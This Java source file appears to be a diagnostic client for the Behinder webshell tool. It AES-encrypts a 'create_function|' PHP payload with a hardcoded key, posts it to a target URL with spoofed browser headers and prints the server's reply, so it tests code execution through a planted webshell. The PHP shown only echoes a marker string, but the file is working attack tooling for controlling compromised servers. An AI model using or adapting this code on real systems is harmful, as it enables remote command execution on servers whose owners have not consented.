import java.util.HashMap;
import java.util.Map;
import net.rebeyond.behinder.utils.Utils;

public class Diag2 {
    public static void main(String[] args) throws Exception {
        String url = args[0];
        // 与 translator.runPhp 完全一致的请求构造
        String phpCode = "echo 'PONGKABA2OK';";
        byte[] key = "e45e329feb5d925b".getBytes("US-ASCII");
        byte[] zeroIV = new byte[16];
        byte[] pt = ("create_function|" + phpCode).getBytes("UTF-8");

        javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(javax.crypto.Cipher.ENCRYPT_MODE, new javax.crypto.spec.SecretKeySpec(key, "AES"), new javax.crypto.spec.IvParameterSpec(zeroIV));
        byte[] enc = c.doFinal(pt);
        String b64 = java.util.Base64.getEncoder().encodeToString(enc);
        String body = "d=" + java.net.URLEncoder.encode(b64, "UTF-8");

        Map<String, String> h = new HashMap<String, String>();
        h.put("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8");
        h.put("Accept-Language", "zh-CN,zh;q=0.9");
        h.put("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
        h.put("Referer", url);
        h.put("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");

        Map<String, Object> r = Utils.sendPostRequestBinary(url, h, body.getBytes("UTF-8"));
        byte[] resp = (byte[])r.get("data");
        System.out.println("LEN=" + resp.length);
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < Math.min(resp.length, 200); i++) sb.append(String.format("%02x", resp[i]));
        System.out.println("HEX=" + sb);
        System.out.println("TXT=[" + new String(resp, "UTF-8") + "]");
    }
}
